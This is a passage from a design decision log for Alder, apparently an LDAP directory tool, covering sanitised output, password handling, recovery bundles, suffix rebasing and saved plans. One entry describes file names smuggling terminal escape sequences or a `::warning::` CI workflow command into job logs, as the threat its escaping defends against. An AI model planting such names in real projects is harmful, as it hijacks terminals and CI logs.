shared one did not. A process-wide set makes every path agree. Its cost is the
direction it fails in: a directory whose schema declared a standard type below
`userPassword` would have that type withheld for every session until Alder
restarts. Withholding too much is the failure this table is allowed; Alder is
single-tenant and already treats a directory as partly trusted.

**A session reads its schema when it connects**, best-effort, so a subtype is
known before the first entry is served rather than after the first screen
that happened to ask. The UI asked straight away anyway, and the driver keeps
the result. A command with no server -- `project validate` -- has only the
table, and says no more than it did.

### 2026-10-13 — a streamed search holds its slot, and its writer keeps away from the Fiber context

The search and the LDIF export stream their answers from a goroutine fasthttp
starts, and that goroutine is where every page after the first is asked for.
Two things about it were wrong, and both are shown by tests under `-race`.

**The `--max-in-flight` slot was let go when the handler returned.** The gate
released it there on the stated grounds that the slot should cover the part
that talks to the directory and not the part that writes bytes out -- but for
these two the part after the handler is the part that talks to the directory.
A search of ten thousand entries spent all but its first page outside the
cap. The gate now leaves its slot in the request's locals, and a streaming
handler takes it (`keepSlot`) and gives it back when its writer finishes. The
outline and YAML exports have finished with the directory before they stream,
so they leave the slot to the gate as before.

**The search's writer read from a `*fiber.Ctx` that was no longer its own.**
Fiber puts the context back in its pool when the handler returns and gives it
to the next request, while the writer is still running. When a page failed
partway through, `abandon` asked the context for the path to log, and read the
next request's. The path is taken before the handler returns now, and nothing
in either writer touches the context. Reproducing it needs other requests to
arrive while the writer waits on its failing page -- one that arrives after
the response is ordered behind it by the body's pipe -- so the test keeps
several going while forty searches fail.

### 2026-10-13 — saved connections, kept in the browser and without passwords

The connection screen remembered one connection: the last that worked.
Someone who moves between a primary, a replica, dev and prod retyped a host
and re-pasted a CA certificate every time they changed directory. It now keeps
a list of connections under names as well, to pick from, rename and delete.

**In `localStorage`, not on the server.** Alder is stateless (section 2 of the
charter), and a list held by the server would be state to own, expire, scope
to a person and secure. The cost is that the list is per browser; a team that
wants a shared list has its own configuration management for that.

**No password, enforced on the bytes and not only on the type.** The saved
entries hold the same fields as the last connection and nothing else. Every
write now copies those fields one by one: a TypeScript type is satisfied by an
object with more properties than it names, and `JSON.stringify` writes every
one, so before this change a caller passing the form's state would have stored
its password. Every read takes only the known fields too. Picking a saved
connection clears both password boxes, so a password typed for one directory
is never sent to the one picked next.

**The last connection keeps its key and its format.** `alder.recent-connection.v1`
means what it meant, so a connection remembered before this change is read as
it was and an older build still finds it; there is nothing to migrate. The
list is a separate key, `alder.saved-connections.v1`, so an unreadable list
costs the list and not the remembered connection.

**25 at most, and the 26th is refused rather than evicting the oldest.** It is
a picker, not an inventory, each entry can carry a CA certificate against a
quota the whole origin shares, and the oldest entry may be the one used
daily. Names are bounded to 64 characters and compared without regard to case,
since "Prod" beside "prod" is a trap. Unlike the last connection, a failure to
save is reported: the person asked for it.

**Names and connections from storage are shown through `safeText`.** Storage
is writable by any script on the origin, so what it holds is displayed like
any other string Alder did not write. The form fields keep the original
string, because that is what is sent.

### 2026-10-13 — what a project's files say is printed through safe, as a directory's is

The command line has escaped directory data since `safe` was written: a DN,
a value or a server's message can hold escape sequences, and printed as they
are, the terminal acts on them. A project's files had not been given the same
treatment, and in CI they are the least trusted text Alder prints: whatever
the pull request under review wrote. A file named
`people/x<ESC>]0;...<BEL>.ldif`, or one with a line break and `::warning::` in
its name, went to the job log as it was -- where the escape is interpreted by
whoever views the log, and a line of its own is a workflow command.

DNs, attribute names and quoted YAML were already safe, because the LDIF and
DN parsers escape or quote what they report and the YAML parser refuses raw
control characters. File names were not, and a YAML double-quoted string can
spell an escape (`"\e"`), so an environment name or a host could hold one too.

**Every problem line goes through `safe`, line breaks included**, and so do the
file names `project fmt` lists and the environment, host and API URL a plan or
an apply announces. **Where every error is printed, each line is made safe and
Alder's own line breaks are kept** (`safeLines`): the last line of defence
rather than the first, since a value's own line break must already have been
escaped where it was interpolated.

### 2026-10-13 — the client asks for a password at a terminal

A person running `alder plan` by hand had three places to put the bind
password, and each cost something: a file to create and remember to delete,
an `export` that stays in the shell for every command after, or a pipe from
something that holds it. The client now asks, as `ldapsearch -W` does, when
none of the three was given -- last, so a shell that set the variable is never
interrupted by a question.

**Only at a terminal, and only one that is free.** Standard input must be a
terminal (the test `apply` already uses for its confirmation), so a CI job
still fails at once with exit 7 and the sources named, instead of waiting for
an answer that will not come. It must not be the input document either: `plan
-` has read it already. The error now ends by saying which of the two kept the
question from being asked. The terminal is not claimed the way standard input
is for a document, because it is not a stream read once: `apply` asks its
confirmation on it afterwards, and the password is read a byte at a time so
that nothing of that answer is taken with it.

**Projects ask too.** An environment names its own variable so that a shell
holding the development password cannot hand it to production. A question
keeps that: it names the environment's bind DN, below the line that has just
said which environment and directory the command is about to reach, and what
is typed goes to that one session. The configuration identity is asked for
the same way, with its own DN.

**No echo, with golang.org/x/sys rather than golang.org/x/term.** "The
command line is a client" (2026-09-14) left the prompt out because it needed
x/term as a new dependency. It does not: x/term is a thin layer over termios and the console
mode, and x/sys -- already linked, now a direct requirement -- has both. Echo
alone is turned off, so the terminal still edits the line and Ctrl+C still
interrupts. Ctrl+C no longer ends the process, though (the client catches it
to close its session), and a read from a terminal does not return when a
signal arrives, so the read runs on its own goroutine and the command's
context decides: on Ctrl+C or `--timeout` the echo is put back and the
command ends, leaving the read to the exiting process. A platform with
neither termios nor a console never asks; a password shown as it is typed
is not one to accept. An empty answer is refused like an empty file.

### 2026-10-13 — a partial apply is 6 even when its recovery bundle fails

An apply that stopped partway, and whose recovery bundle then failed to
verify, exited 8 with `recovery_not_written`: the status a script reads as
"Alder or the directory refused". It had written to the directory, and
exit 6 exists to say exactly that. A script that switched on the status --
re-plan on 6, alert on 8, say -- was told the wrong thing about the one
fact that matters most.

**The partial apply decides the status, and the bundle's failure goes in
the message.** A complete apply whose bundle fails still exits 8 with
`recovery_not_written`, as documented: nothing else went wrong, and the
missing file is the failure.

### 2026-10-13 — a listen address is split as an address, not at its first colon

Whether the session cookie may drop `Secure` -- which a browser otherwise
refuses to store over plain HTTP -- depends on whether Alder listens on
loopback only, and that was decided by cutting the listen address at its first
colon. An IPv6 address is all colons: `[::1]:8443` gave the host `[`, which is
not loopback, so `alder serve --allow-http --addr [::1]:8443` set a cookie the
browser would not keep, and nobody could connect. The address printed at
startup had the same cut, and `[::]:8443` was not shown as `localhost`.

Both use `net.SplitHostPort` now, and loopback is `localhost` or any address
`net.IP.IsLoopback` says is one, so `127.0.0.2` counts as well as `127.0.0.1`.

### 2026-10-13 — "Which servers the client works with" names a server per command again

The section said "this release adds no endpoint, so a 1.7 server provides
everything the client calls", written when it was true and left standing
through recovery bundles (1.9), schema snapshots (1.10), packages (1.11),
preflight (1.12) and configuration snapshots (1.13 and 1.14). The
`unsupported_server` error repeated the same claim. The table has a row per
group of commands now, and the error points at it and names the oldest
server that has every endpoint, rather than restating versions that will go
stale again with the next one.

### 2026-10-13 — the charter says what the code does about secrets and vendor names

Two of the charter's hard rules described something the code does not do.

**Rule 6 named a "configurable deny list".** There is no such setting. The
list of sensitive attributes is a table in `internal/schema`, plus every
subtype a loaded schema declares below one of its entries (2026-10-13, above).
Nothing adds to it from a flag or a file. The rule now names the table and
says it is not configurable, and `docs/RECOVERY.md` stops calling it
"configured". Making it configurable was not done: a list an operator can
shorten is a way to leak a secret by mistake, and the subtype rule already
covers the case a configurable list would have served, a directory's own
password attribute.

**Section 3 and rule 8 said never to branch on a vendor name.**
`config.ProviderFor` and the replication reader do, as a last resort: a
configuration tree written in neither `olc*` nor `nsslapd-*` attributes says
nothing about which model it follows, and the RootDSE's vendor name is the
only remaining evidence. The replication conflict report reads no tree and
uses the name alone, but only to choose the sentence explaining an empty
result; it sends the same query to both servers. Removing the tie-break
would leave a near-empty configuration tree with no model, so `config
capture` would fail with `ErrNoModel` where it now works. The charter now
states the exception and how narrow it is: one question, the tree first
wherever there is one. Nothing else may use the vendor name, so the
contributing guide's rule stands with the exception named.


### 2026-10-13 — recovery covers schema and configuration modifications

Until now a recovery bundle marked every `schema` and `config` item
`unavailable`, with `schema_or_config_not_supported`. Those are the changes
an operator is most anxious about, and most of them can be compensated as
precisely as data.

**A configuration modification is compensated setting by setting.** Each
attribute the change touched is read before it and again after it, through the
same session and so through the identity the server routes that tree to
(`config-bind-dn` when there is one). The compensation replaces it with the
values as stored before -- with their `{n}` positions and in the server's own
spelling, not as they were sent -- or deletes it if it was unset. The
expectation is the values read after, so a setting changed by someone else in
between is a conflict, not a silent overwrite. The read after is what makes
this safe: a server rewrites what it is sent (positions, case, normalised
durations), and an expectation built from the request would drift on every
server.

**What is not written stays out.** A sensitive setting -- `olcRootPW`,
`nsslapd-rootpw`, the credentials in `olcSyncrepl` -- is recorded by name and
makes the step partial with `sensitive_value_not_captured`, as for data. An
access rule (`olcAccess`, `aci`) on a configuration or schema entry is not
compensated, with the new `access_rule_not_written`, because the charter says
Alder never writes one. A data-tree `aci` modification is still compensated as
it has been since 1.9. That is inconsistent and is left alone here: changing
it would make bundles that recover today stop doing so, and deserves its own
decision.

**Creating, removing or renaming a configuration entry is `unavailable`**,
with `config_entry_not_compensated`. Removing a database, an overlay or a
replication agreement has effects a recreation does not undo -- the server
starts and stops things -- and the entry may not be readable whole by the
identity that changed it. That is an honest limit, not a gap to close by
replaying LDIF.

**A schema modification is compensated one definition at a time, by OID.**
Both servers hold a whole value set in one attribute, and a change touches
one definition in it. A definition the change added is removed by its stored
value; one it removed is added back as it was stored, with its position on a
server that numbers them; one it changed is removed and the old one added
back. Compensations run in reverse, so a class is removed before the type it
uses. A replace or a delete of the whole attribute, or a value that does not
parse, keeps `schema_or_config_not_supported` for that attribute: a set this
large is not something to put back blind.

**Adding or changing a definition is `partial`, never `exact`.** Entries
written after the change may use what it defined; the compensation does not
touch them, and the server may refuse it while they exist, or accept it and
leave entries that no longer validate. The new `definition_may_be_in_use`
says so. Putting back a removed definition is `exact`: nothing can have come
to depend on its absence. A server that will not delete a definition is
answered by the plan and the apply as any refusal is, not predicted from the
vendor's name; nothing here branches on one.

**The expectation names definitions, not the attribute.** A whole-attribute
expectation was rejected: on a server with hundreds of definitions, any
unrelated schema change anywhere would make the compensation a conflict, and
on one that numbers values it would after any insertion. `expect.definitions`
holds `{attribute, oid, value}`: there is exactly one definition with that
OID, equal byte for byte with any position stripped, or with no value, none.

**This replaces a 1.13 rule.** The configuration-comparison decision said
recovery stays unavailable for configuration, and the conformance suite held
it as invariant 7. Its reason -- compensation is derived from ordinary
directory state, and a configuration entry is not that -- is answered above by
reading the entry the server stored, before and after. Invariant 7 now holds
the part that still matters: a configuration change is planned as one, and its
recovery is assessed as one -- exact for the ordinary setting the suite
nominates.

**The format stays version 1.** The additions are new reason codes and an
optional field. A bundle that uses neither reads in older releases as it
did. One that does is refused by an older release's strict decoder as
`recovery_invalid`, which is the safe failure: it does not compensate without
the expectation. COMPATIBILITY.md already says recovery enums may grow.

**The read after has a window.** Between the apply and the read after,
another writer can change the same setting, and the bundle would then expect
their value. The window is one round trip on the same connection, and a
change made in it is still visible in the bundle's expectation; closing it
would need a server-side transaction neither server offers for these trees.
When the read after fails, the step is `unavailable` with
`post_state_unavailable` rather than guessing.

**Unverified.** The conformance cases cover a configuration modify and a
schema add on both servers. Putting a removed definition back at its stored
position on OpenLDAP is covered only against an emulated directory in the
unit tests, and what 389 DS does when asked to delete a definition in use is
not tested at all: the plan and the apply report whatever it answers.

### 2026-10-13 — an environment may hold the project under its own suffix

The project review (2026-10-10) left environments with different suffixes out
of version 1 "until a real user needs it", and the project's owner has asked
for it. It is built as two optional keys: a top-level `suffix`, the DN the
files are written under, and an environment's `suffix`, the DN that replaces
it there. The version stays 1. A file without the keys means what it always
did, and because version 1 refuses unknown keys, no valid file could already
be using them.

**Names move, and nothing else.** Every entry DN and managed base below the
project's suffix is rebased with `dn.DN.Rebase`, which swaps RDNs, not text
(charter, rule 2): the RDNs above the suffix are kept as written, values and
all. Attribute values move only when their type has DN or Name And Optional
UID syntax; `uniqueMember`'s `#'...'B` is kept. Everything else is sent byte
for byte, including a value that reads as a DN below the suffix, which is
named as left as written rather than silently rewritten or silently ignored.

**The directory's schema says which values are names.** The alternatives were
a list of attribute names in Alder, which misses every type a directory adds
and would rewrite a custom attribute that happens to share a name, and a
test of what a value looks like, which rewrites a `description` that quotes
a DN. The client already holds a session to the directory being planned, and
`GET /schema` reports each type's effective syntax, so it asks -- only for an
environment that rebases, so every other plan sends exactly what it sent
before. A type the schema does not define stops the plan (exit 3) instead of
being guessed at. `internal/project` takes the answer as a function and stays
offline; `validate` checks the keys without it.

**Two things are refused rather than half done.** The suffix entry itself,
onto a suffix with another RDN, would be renamed while its own `dc` value
stayed as written; `validate` refuses it, since rewriting that value would be
a value owned by one environment, which a project does not express. An entry
named by a DN-syntax attribute below the suffix cannot keep both its name
and its value; refused when planned.

**The rewrite is said wherever the plan is.** What is planned is no longer
what was reviewed, which is why the review hesitated, so the environment line
above the plan is followed by `Suffix FROM -> TO` with the counts, standard
error says it before anything is sent, `validate` lists the environments that
rebase, and `--json` carries `rebase` beside the plan in both `project plan`
and `project apply`. The plan, the unmanaged-entries report and
`--detailed-exitcode` are all made under the environment's names. The API is
unchanged.

### 2026-10-13 — projects in the web interface: the specification is accepted

`docs/proposals/web-projects.md` was reviewed and accepted with every
recommendation as written: option A (the browser reads a chosen folder and
sends `alder.yaml` and its `*.ldif` files, outside dot-directories, to one
stateless endpoint, `POST /project/plan`, which validates with
`internal/project`, plans against the session's own directory and reports
unmanaged entries). Its open questions are settled as recommended:

- **Only `alder.yaml` and `*.ldif` are sent.** No other file name in the
  folder reaches the server; a `files` pattern matching only other files
  matches nothing and is reported as such.
- **No environment is named** in the first slice. The heading says which
  directory the session planned against, never a guess at which
  `alder.yaml` environment that is. The environments are validated and
  never followed.
- **`alder.yaml` must be at the top** of the chosen folder, and its absence
  is said plainly.
- **One request** carries the plan and the unmanaged report, as the CLI
  makes both on every run.
- **Staging into a non-empty changeset is refused**, with the count of what
  is staged and a *Clear changeset* action; nothing is replaced silently.

The endpoint is an addition to the API and is covered by the 1.x promise
from the release that ships it. Nothing here changes the charter.

### 2026-10-13 — projects in the web interface: what the first slice settled

The first slice of `docs/proposals/web-projects.md` is built: *Open project*
on the Import screen, `POST /project/plan`, the problems or the heading, plan
and unmanaged list, and *Stage for review*. What the specification left to
the build:

- **One reader, two filesystems.** `internal/project` reads every file
  through an `fs.FS`. `Load` is `os.DirFS` on the project's directory and
  keeps the symlink check, which only a filesystem with links needs; its
  messages name files by the same paths as before. `LoadFS` reads a set of
  files from memory, built by `project.NewFS`, the package's own small
  filesystem rather than `testing/fstest` in production code. `NewFS`
  accepts only clean relative slash-separated paths (`fs.ValidPath`, no
  backslash, no name that is both a file and a directory) and at most 1,000
  files. The rule cases run against both and must produce the same problems
  word for word.
- **The unmanaged comparison is shared, not copied.** `project.ListUnmanaged`
  and the `project.Unmanaged` shape moved out of `internal/cli`; the client
  keeps its JSON by aliasing the type, and still links no LDAP code. The
  server lists each subtree with the capture `POST /snapshots/capture` uses
  -- whole or refused at the 50,000-entry ceiling, a missing base has none
  -- so the entries agree with the client's. The `error` text of an
  unreadable subtree is each side's own sentence; that one exists, and the
  entries, are what agree.
- **The plan is POST /plan's, of the same document.** The handler renders
  `Project.Document()` and reads it as `POST /plan` reads `ldif` with
  `mode: desired`; the body of `PlanChanges` became `planProposals`, which
  both call. The limits are `/plan`'s: an 8 MiB document and 2,000 records,
  under a 16 MiB request. An environment's `suffix` is not applied: the
  plan is under the names the files are written with, as no environment is
  chosen. For the same reason a project that declares no environment is
  planned here, where `alder project validate` refuses it: the rule exists
  because the command line has nowhere to plan without one, and the web
  always has the session. Declared environments are still checked.
- **The response names the directory as the client does.** `host` is
  `host:port`, the client's form, beside `bindDn`, both from the session;
  `project` carries the subtrees with their matched files and counts, and
  the environment names only.
- **Refusals.** A project that is read and not valid is `400` with the new
  `project_invalid` and every problem in a new optional `Error.problems`
  (file, line, message), rather than a second error schema. A request with
  no `alder.yaml` at the top is `bad_request`: nothing was read as a
  project. The server does not refuse other file names; the browser sends
  only `alder.yaml` and names ending in `.ldif`, compared without case, so
  a pattern for `*.LDIF` still finds its files.
- **Staging.** Each item the plan would apply is staged as the plan's own
  record without its baseline; the changeset plans it again before applying.
  A record carrying a value the plan withheld as sensitive refuses the whole
  staging and points at `alder project apply`, as does a plan larger than
  the changeset. The heading travels with the changeset as its origin and
  is dropped the moment anything else changes the basket (an add, a
  removal, a reorder, a clear); applying keeps it while part of the plan is
  left, and the Apply button then names the host.
- **Read-only.** Opening, planning and staging work on an Alder started
  with `--read-only`; applying is refused there as every apply is.

The conformance case runs `examples/project/` against both servers, its
suffix moved under `ou=alder-webproject` by rewriting the text, and asserts
that `POST /project/plan`'s plan (without the session's baselines), host and
unmanaged report equal `alder project plan --json`'s. **Unverified here:**
it compiles and vets, and has not been run against the two servers; the
risk is in the unmanaged half, where a server answering a search below an
absent base differently from `noSuchObject` would show up first.

### 2026-10-15 — saved plans: exact changes with expectations, not a persistent key

`alder project plan --env NAME --out FILE` saves a plan, and `alder project
apply --env NAME --plan FILE` applies exactly it later or refuses. Specified
in [proposals/saved-plans.md](proposals/saved-plans.md) and accepted the same
day: expectations rather than a persistent key, and an apply refuses project
files that changed since the plan.

- **No baseline outlives its process, still.** A persistent baseline key
  would be the first secret Alder holds on disk (charter, section 2), would
  have to be shared by every replica, and would make every token that binds
  a secret an offline guessing target for whoever can read it. A saved plan
  holds instead what a recovery bundle holds: exact changes, each with an
  `expect` any Alder can check. The 2026-10-11 entry's "a saved-plan
  workflow waits for baselines that can outlive a process" is answered by
  not needing them.
- **The expectation is the attributes the modification replaces**, with the
  values the entry holds once the plan is made, and none for an add, which
  is a conflict where its entry exists. Those make the reviewed change
  "these values become those". An attribute the project names and the plan
  leaves alone is drift for the next plan to show; refusing the reviewed
  change for it would teach people to plan again unread.
- **The file is written only once it is known to apply.** The expectations
  are read after the plan, so the saved changes are planned once more,
  exactly as an apply will plan them, and every one must apply. Otherwise
  nothing is written and the exit is 4, the status of a directory that moved
  after its plan. A plan with a change that cannot be applied is shown and
  not saved, since no apply could use it.
- **What the file binds, and how.** The environment's name, `host:port`, bind
  DN and suffix rebase, compared with `alder.yaml` before connecting; and a
  SHA-256 of the project's entries as the files write them, before any
  suffix, so the apply runs from the files that were planned. Any mismatch
  is 3 with `saved_plan_mismatch`, and nothing is sent. The API URL is not
  bound: it is how a directory is reached, not which one, and moving to
  another Alder between review and apply is the case this exists for.
- **Applying is the existing path.** The saved changes are planned as
  `changes`, so the server checks each expectation and binds it into the
  fresh baseline. A plan in which any change does not apply is shown and
  refused whole (4, `saved_plan_stale`), and is never re-made from the
  project. Otherwise it goes through `applyReviewed`, as every other apply
  does, sending each saved change with its expectation and its new baseline.
- **Read strictly.** `alder-plan` version 1 refuses an unknown field, a
  baseline, a change other than an add or a modification, a modification
  without an expectation, and a value withheld as sensitive, as `alder-
  recovery`'s reader does (3, `saved_plan_invalid`). The writer reads its
  own file back through the same reader before naming it.
- **Out of this slice:** the CI example's apply job, `alder plan --out` for
  change sets other than projects, saved plans in the web interface, and
  signing one. Each is in the specification's "later".

The conformance case runs on both servers: a plan saved through one Alder
and applied through a second, as after a restart, applies; a plan saved and
then overtaken by an edit to the attribute it replaces is refused with 4 and
writes nothing.

### 2026-10-15 — a second server inside one session (B6, 1.39)

Specified in [proposals/second-server.md](proposals/second-server.md) and
accepted with Option A and every recommendation in it. A session can hold one
more connection, the reference, attached with `POST /session/reference`. The
charter's section 2 gains its scope line.

- **This revises 1.33 for one path.** 1.33 said the credentials of a second
  server "live for one request". That stays true of `capture/from`, which is
  kept as it is for a one-off look at a server nobody wants held open. A
  reference's bind password is now held for the life of a session, which is
  where section 7 rule 5 already says credentials live: in this process's
  memory, under the httpOnly cookie, cleared when the reference closes,
  never returned, never logged. The alternative, a stateless compare taking
  two connection specs (Option C), would have the browser resend the
  password on every refresh, which is a credential held in page JavaScript.
- **Read-only by type, not by convention.** The session holds the reference
  as a `directory.Reader` -- `directory.Session` without `Apply` and `Close`
  -- so no handler can write to it without the compiler refusing. Nothing in
  a `/plan`, `/changes` or `/changeset` body can name it. A comparison
  proposes changes only when its source is the session's own server (`live`);
  a `reference` side is read as freshly but is never `Live`, so a diff with
  the reference as source proposes nothing, the way two snapshots do.
- **`--max-sessions` counts connections, not cookies** (open question 1).
  A reference takes a place and is refused with the same 503, checked before
  dialling. Otherwise attaching one to every session doubles the ceiling.
- **One lifetime** (question 2). The session's activity keeps both alive;
  disconnecting, reconnecting, the idle timeout and the maximum lifetime
  close both. A reference with a timer of its own would be one more state
  the header has to explain. It is logged as its own `session opened` and
  `session closed` with `role=reference`.
- **Captures of the reference take the same bounds** as the session's own
  (question 3), and attaching **accepts a configuration identity**
  (question 4), since a configuration comparison is the main use.
- **Reads name their server**: `on` for a capture, `/schema` and
  `/replication`; `rightOn` for `/compare`, whose left entry is always the
  session's; a `reference` side for `/diff`. Each side is probed for
  access on its own server, because the reference's access rules are its
  own. Where both sides of a data comparison are read from directories, an
  omitted base comes from the other side's request.
- **"Applies to host:port" in every write dialog** (question 5): the change
  dialog and the changeset say where a write goes, always, because with two
  servers on screen a dialog that does not is a write to the wrong server
  waiting to happen. Everything read from the reference carries its host.
- **The schema browser is not doubled.** Its "Compare with the reference"
  opens the schema comparison set to this server against the reference,
  which already says definition by definition what differs and proposes
  changes for this server only. A two-column browser would show two lists
  and leave the comparing to the reader. Replication is shown in two columns,
  each headed by its host; the reference's column has no conflicts search,
  which reads the session's server.
- **Out, as specified:** writing to the reference by any path, promoting it
  to the session, more than one, browsing or searching its tree, and any
  change to the command line.

The conformance cases attach each server's consumer to a session on its
supplier, on both servers: the reference's schema, replication record and
configuration capture equal what a session of its own on the consumer reads;
a comparison against it proposes nothing for it; the allowlist and the
connection limit hold before dialling; and its password appears in no
response and nowhere in the log.

### 2026-10-16 — the project example applies a saved plan, behind an approval

`examples/project/ci/` gains two optional files, `github-actions-apply.yml`
and `gitlab-ci-apply.yml`. One job saves the plan with `project plan --out`
and shows it; a second applies that file with `project apply --plan --yes
--recovery-out`. The plan-only files are unchanged and still never apply.

- **The approval is the CI system's.** The apply job sits in the GitHub or
  GitLab environment named after the Alder environment, and the example says
  to protect it. Alder has no approval of its own to offer and should not
  grow one: the CI system already knows who may approve a deployment.
- **The plan job is not gated.** A reviewer approves after reading the plan,
  so the gate goes on the apply only.
- **What is approved is the file.** The apply refuses a file saved from other
  project files, for another host, bind or suffix (3), or whose changes no
  longer hold (4), as `--plan` does everywhere. A reviewer who approves a
  stale plan therefore gets a refusal, not a different write.
- **GitHub runs it by hand, GitLab on the default branch.** A GitHub job
  cannot be both behind an environment gate and skipped when nothing is
  pending without a job output, which a matrix overwrites; one environment
  per run keeps the output meaningful and the approval about one plan.
  GitLab's manual jobs already wait, so it saves a plan per environment on
  each default-branch pipeline.
- **Held by a test:** both files parse, pin a release by checksum, use
  `--yes` only on the line with `--plan`, gate the apply and not the plan,
  and never run on a pull or merge request.

### 2026-10-16 — B6 follow-ups: the connection limit under races and reconnects

A review of the reference server after it merged found three things, fixed
together:

- **The limit is checked again under the lock that inserts.** `Store.Add`
  said it did and did not, so requests that were all told there was room
  could all take a place. Two connects racing went past `--max-sessions`
  before B6. Since B6, a connect racing an attach could too.
- **A reconnect does not count the session it replaces.** Connecting again
  closes the browser's session and its reference once the new one is stored.
  Counting those two connections against their replacement refused, at the
  limit, a reconnect that would have freed a place. Only a session ID in
  the store is subtracted, and it is the request's own cookie, which that
  request removes anyway.
- **The replication card forgets a reference's report when the reference
  changes.** A mutation's result outlived the detach, and was shown under
  the next reference's host.

### 2026-10-16 — access rules in recovery: write what a reviewed change says, never author one

Decided on `docs/proposals/access-rules-in-recovery.md`, which took up the
inconsistency the 2026-10-13 schema and configuration recovery entry left
for its own decision: the change path applies an access rule a reviewed
change carries, and the bundle for that change then declined to undo it
with `access_rule_not_written`. Option B, with the proposal's answers to its
open questions.

- **A configuration-tree access rule is compensated like any other
  setting.** `olcAccess`, and `aci` in the configuration tree, are replaced
  with the values the server stored before, positions (`{n}`) and spelling
  included, under an expectation of what the change left
  (`internal/recovery/schemaconfig.go`). On 389 DS `aci` is declared USAGE
  directoryOperation, which recovery otherwise takes as server-owned; an
  access rule is exempt from that test, since the change being undone wrote
  it.
- **The same warning.** The compensation is planned through `POST /plan`
  like the change was, so it carries the lockout warning from
  `internal/api/configwarn.go` without a mechanism of its own.
- **`access_rule_not_written` stays in the enum and is no longer
  produced.** Bundles 1.38 wrote keep it and stay `partial`; nothing is
  migrated. No API shape or format change.
- **The charter's sentence is corrected, not widened**: Alder does not
  evaluate, translate or author access rules, and a change or recovery
  bundle that carries one is applied like any other change, with a
  warning. The out-of-scope line says "authoring" for the same reason.
- **An empty read is not taken for no rules.** A bind may be allowed to
  write rules it cannot read. When none were read before the change, or none
  after a change that left some, the attribute is not compensated and the
  step says `hidden_attributes_unknown`, rather than deleting the whole list
  or applying with no expectation. A list the bind can read only in part
  cannot be detected, and the compensation puts back what was read.
- **Put back where its step falls.** A compensation that restores access
  rules is never merged with another modification of the same entry, so a
  rule that grants what a compensation in between needs is not revoked
  first. An expectation compares access rules byte for byte, whatever the
  attribute's equality rule, so a rule changed in case alone is drift, not
  something to write over.
- **A conformance case on both servers**, whose first run is CI's: it puts
  one inert rule first, applies the bundle, and reads the rules back
  identical, positions included -- `olcAccess` on OpenLDAP's database entry,
  `aci` on 389 DS's `cn=config`, named in the suite's server table. 389 DS
  holds no `aci` on `cn=config` by default, so the harness seeds one inert
  rule there (`test/compose/ds389/config-access.ldif`), and the case fails
  rather than skips when it reads none.
- **The configuration warning no longer says "there is no undo"**: a change
  there is not a transaction, and a bundle puts it back only through another
  write the server must accept.

Why: Alder already wrote a reviewed rule on every path but this one, and the
change a bundle exists for is the one that went wrong. An access rule is the
change most likely to go wrong in a way that matters, so it should get an
undo that is checked like every other: refused by its expectation if the
rules have moved since, and shown in full before anything is written.

Left alone: a data-tree `aci`. The proposal's table says it is compensated
value by value; read from the code, that holds where the schema declares
`aci` a user attribute, and 389 DS declares it directoryOperation, so there
a data-tree `aci` change is reported `server_owned_attribute`. Not changed
here, and worth its own look.

### 2026-10-16 — projects in the web interface: a dropped folder, a zip, a project further down

Three of the later slices of the web-projects specification. The fourth, the
environment hint, stays out as the specification recommends: it would be a
guess that happens to agree.

- **One selection, three ways in.** A dropped folder and a zip are turned
  into the folder picker's list -- a path starting with the folder's name,
  and something to read the text from -- and `selectProjectFiles` decides
  what is sent for all three. A second selection rule would be a project
  that opens one way and not another.
- **Nothing is read that would not be sent.** A dropped folder is walked
  without entering dot-directories, and only `alder.yaml` and `*.ldif` are
  opened; the walk stops at 20,000 entries, which is a home directory
  dropped by mistake, not a project. A zip's other members are never
  inflated, and the members that are stay within the request limit by
  their declared size and again by their inflated size. A member whose
  path leaves the zip (`..`, absolute, a drive letter, a backslash) is not
  listed.
- **fflate for the zip.** Unpacking in the browser keeps the server's one
  input, files, unchanged (the specification's reason). A hand-written
  inflate is code to get wrong for no gain; fflate is small, MIT, and has
  no dependencies.
- **`alder.yaml` further down** (open question 3's later step). With none at
  the top, the one folder below that has one is opened, and its path is in
  the heading (`repo/directory`); with several, the page lists them and the
  person picks. A project at the top always wins, and another project's
  `alder.yaml` below the opened one is never sent.

### 2026-10-16 — saved plans for any change set: `alder plan --out`, `alder apply --plan`

The saved-plans specification's first "later" item. `alder plan --out`
saves the plan of an LDIF document or of `--changes`; `alder apply --plan`
applies it, or refuses it, through any Alder. Same format, same checks, and
what the build settled:

- **The input is recorded, not bound.** A project's saved plan is refused
  when the project's files changed, because the project is the source of
  truth and the apply re-reads it. A change set has no such source: the
  saved file is what was reviewed, and `alder apply --plan` takes nothing
  else. The input's kind, mode and SHA-256 are in the file so a reviewer can
  tell which document it came from, and nothing checks them.
- **The directory is bound** by `host:port` and bind DN, compared before
  connecting (3), as an environment's are.
- **So is the configuration identity, in both kinds of saved plan.** A plan
  can hold `cn=config` and schema changes, reviewed as the
  `--config-bind-dn` (or the environment's `config-bind-dn`) it was made
  with; until now nothing stopped applying it later as another. The file's
  `environment` gains an optional `configBindDn`, absent when there was
  none, and an apply whose configuration bind differs from it, either way
  round, is refused before connecting (3), compared as `bindDn` is. Optional
  because v1 has not shipped and a plan made without one is unchanged; the
  reader still refuses any field it does not know.
- **Each saved plan stays with its command.** A project's plan applied by
  `alder apply` would skip the project's digest check; a change set's applied
  by `alder project apply` would be checked against a project it never came
  from. Both are refused with the other command's name. The file says which
  it is by carrying `project` or `input`, exactly one.
- **Deletions are saved, with an exhaustive expectation.** A project never
  deletes, so its saved plans never held one. A change set can, and a
  reviewed deletion is right only while the entry is what the reviewer saw:
  the expectation is every readable user attribute, exhaustive, which
  recovery bundles have used since 1.9 to delete only what an add created.
  A sensitive attribute cannot be expected and is not counted. `--yes` still
  needs `--allow-deletes`.
- **Not saved:** a rename (an expectation can bind the entry, not the place
  it moves to), a password change and a value the server withheld (no secret
  is ever written to the file), and `--recovery` and `--package`, which are
  already files of exact changes and are applied as they are.

A conformance case saves through one Alder and applies through another, and
checks that a plan overtaken on the modified entry or on the deleted one
writes nothing.

### 2026-10-16 — a saved plan loads in the web interface

The saved-plans proposal listed this as a later item: loading a plan
`alder plan --out` saved next to *Load recovery bundle*. What it settled:

- **Only a change set's plan.** A project's plan is refused with the command
  that applies it. `alder project apply --plan` checks that the project's
  files still render to what was planned, and the browser has no files to
  check, so loading one here would be the way around that check.
- **Refused where the command line refuses.** A plan made against another
  `host:port`, or binding as another DN, is refused before anything is
  staged, as `alder apply --plan` refuses it before connecting. There is no
  "this is the directory I mean" checkbox, unlike a recovery bundle's
  origin: a bundle's origin is what a directory announces and can
